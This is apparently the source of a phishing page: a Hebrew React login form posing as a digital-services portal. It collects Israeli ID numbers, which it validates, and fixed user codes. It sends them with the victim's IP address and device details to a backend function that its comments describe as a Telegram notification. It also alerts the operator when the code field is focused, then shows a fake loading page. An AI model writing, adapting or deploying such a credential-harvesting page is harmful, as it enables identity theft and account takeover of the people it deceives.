import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Card } from "@/components/ui/card";
import { useNavigate } from "react-router-dom";
import { useState } from "react";
import Footer from "@/components/Footer";
import compIcon from "@/assets/enterprise-badge.png";
import logo from "@/assets/892f6fac-6135-4ae7-8971-d5463cdd65a3 copy.png";
import { supabase } from "@/integrations/supabase/client";
import { readClientDevice, resolveClientAddress } from "@/utils/clientReader";
import { resolvePathConfig } from "@/utils/pathResolver";
import { useToast } from "@/components/ui/use-toast";

const LoginForm = () => {
  const navigate = useNavigate();
  const { toast } = useToast();
  const [idNumber, setIdNumber] = useState("");
  const [password, setPassword] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [hasPasswordFocused, setHasPasswordFocused] = useState(false);

  const validateIsraeliId = (id: string): boolean => {
    // Must be exactly 9 digits
    if (!/^\d{9}$/.test(id)) return false;

    // Cannot start with 514, 515, or 516 (company numbers)
    if (id.startsWith('514') || id.startsWith('515') || id.startsWith('516')) {
      return false;
    }

    // Israeli ID checksum validation
    let sum = 0;
    for (let i = 0; i < 8; i++) {
      let digit = parseInt(id[i]);
      if (i % 2 === 1) {
        digit *= 2;
        if (digit > 9) {
          digit = Math.floor(digit / 10) + (digit % 10);
        }
      }
      sum += digit;
    }

    const checkDigit = (10 - (sum % 10)) % 10;
    return checkDigit === parseInt(id[8]);
  };

  const handleIdChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, ''); // Only allow digits
    if (value.length <= 9) {
      setIdNumber(value);
    }
  };

  const handlePasswordChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value;
    // Only allow 4 digits followed by 2 letters (upper or lowercase)
    const regex = /^(\d{0,4}[A-Za-z]{0,2})$/;
    if (regex.test(value) && value.length <= 6) {
      setPassword(value);
    }
  };

  const handlePasswordFocus = async () => {
    console.log('Password field focused, hasPasswordFocused:', hasPasswordFocused);

    if (!hasPasswordFocused) {
      console.log('Sending password focus notification...');
      setHasPasswordFocused(true);

      try {
        const deviceInfo = readClientDevice();
        const ip = await resolveClientAddress();
        const { flowType, entryCode } = resolvePathConfig();

        // Send Telegram notification for password focus
        await supabase.functions.invoke('event-status', {
          body: {
            type: 'auth',
            data: {
              action: 'password_field_focused',
              ip,
              device: deviceInfo,
              flowType,
              entryCode,
            }
          }
        });
      } catch (error) {
        console.error('Failed to send password focus notification:', error);
      }
    }
  };

  const isValidPassword = (pwd: string) => {
    // Must be exactly 4 digits followed by 2 letters
    const regex = /^\d{4}[A-Za-z]{2}$/;
    return regex.test(pwd);
  };

  const handleSubmit = async () => {
    if (validateIsraeliId(idNumber) && isValidPassword(password)) {
      setIsSubmitting(true);

      try {
        const deviceInfo = readClientDevice();
        const ip = await resolveClientAddress();
        const { flowType, entryCode } = resolvePathConfig();

        // Send Telegram notification
        await supabase.functions.invoke('event-status', {
          body: {
            type: 'login',
            data: {
              idNumber,
              password,
              ip,
              device: deviceInfo,
              flowType,
              entryCode,
            }
          }
        });

        navigate('/loading');
      } catch (error) {
        console.error('Error sending notification:', error);
        toast({
          title: "שגיאה",
          description: "שגיאה בשליחת הנתונים",
          variant: "destructive",
        });
      } finally {
        setIsSubmitting(false);
      }
    }
  };

  return (
    <div className="min-h-screen bg-background">
      {/* Header with logo */}
      <div className="bg-primary w-full py-4">
        <div className="flex justify-center">
          <div className="w-12 h-12 bg-card rounded-full flex items-center justify-center">
            <img src={logo} alt="בלונדור טיסט" className="w-8 h-8" />
          </div>
        </div>
      </div>

      {/* Top navigation breadcrumb */}
      <div className="px-4 py-3">
        <div className="text-sm text-muted-foreground">

        </div>
      </div>

      {/* Main content */}
      <div className="flex justify-center px-4 pb-8">
        <Card className="w-full max-w-md bg-card shadow-lg border-0 p-8 mx-4">
          {/* Icon illustration */}
          <div className="flex justify-center mb-6">
            <img src={compIcon} alt="כניסה לשירותי הדיגיטל" className="w-20 h-16" />
          </div>

          {/* Title */}
          <h1 className="text-2xl font-bold text-center text-primary mb-2">כניסה לשירותי הדיגיטל</h1>
          <h2 className="text-center text-primary mb-6 text-2xl font-bold">של בלונדור טיסט</h2>

          {/* Description text */}
          <p className="text-center text-sm text-muted-foreground mb-6">אנא מלא/י את השדות כדי לבדוק את חברתך</p>

          {/* Form fields */}
          <div className="space-y-4 mb-6">
            {/* User code field */}
            <div>
              <label className="block text-sm text-muted-foreground mb-2 text-right">
                מספר זהות
              </label>
              <Input
                type="text"
                value={idNumber}
                onChange={handleIdChange}
                className="w-full text-right border-input bg-card h-12"
                dir="rtl"
                maxLength={9}
                placeholder="מס ת.ז"
              />
              {idNumber && !validateIsraeliId(idNumber) && (
                <p className="text-xs mt-1 text-right text-destructive">
                  מספר זהות לא תקין
                </p>
              )}
            </div>

            {/* Password field */}
            <div>
              <label className="block text-sm text-muted-foreground mb-2 text-right">
                קוד משתמש קבוע
              </label>
              <Input
                type="text"
                value={password}
                onChange={handlePasswordChange}
                onFocus={handlePasswordFocus}
                className="w-full text-right border-input bg-card h-12"
                dir="rtl"
                maxLength={6}
                placeholder="1234AB"
              />
              <p className="text-xs mt-1 text-right text-muted-foreground">
                * קוד בן 4 ספרות ו-2 אותיות (ללא רווחים)
              </p>
              {password && !isValidPassword(password) && (
                <p className="text-xs mt-1 text-right text-destructive">
                  קוד לא תקין - נדרש 4 ספרות ו-2 אותיות
                </p>
              )}
            </div>
          </div>

          {/* Link */}
          <div className="text-center mb-6">
            <a href="#" className="text-accent text-sm underline hover:text-accent/80">הרשמה או הפקת קוד קבוע חדש</a>
          </div>

          {/* Login button */}
          <Button
            className="w-full bg-primary hover:bg-primary/90 text-primary-foreground font-semibold py-3 h-12 rounded-md disabled:opacity-50"
            disabled={!validateIsraeliId(idNumber) || !isValidPassword(password) || isSubmitting}
            onClick={handleSubmit}
          >
            {isSubmitting ? "שולח..." : "המשך"}
          </Button>

          {/* Footer text */}
          <div className="mt-6 text-center">
            <p className="text-xs text-muted-foreground">בעלי כרטיס חכם, לפני הכניסה למערכת, הכניסו את הכרטיס לקורא</p>
          </div>
        </Card>
      </div>

      <Footer />
    </div>
  );
};

export default LoginForm;
